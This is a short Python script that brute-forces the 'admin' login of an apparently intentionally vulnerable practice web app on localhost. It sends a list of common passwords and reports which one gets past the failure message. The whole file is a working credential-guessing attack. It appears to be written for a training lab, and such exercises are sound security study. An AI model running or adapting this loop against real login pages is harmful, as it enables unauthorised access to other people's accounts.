import re
import requests

base = "http://127.0.0.1:5000"
brute_url = base + "/vulnerabilities/brute/"

username = "admin"
passwords = ["1234", "4321", "password", "admin", "qwerty"]

session = requests.Session()

for pwd in passwords:
    params = {
        "Login": "Login",
        "username": username,
        "password": pwd,
    }
    r = session.get(brute_url, params=params)
    if "Username and/or password incorrect" not in r.text:
        print("FOUND:", pwd)
        break
    else:
        print("Wrong:", pwd)
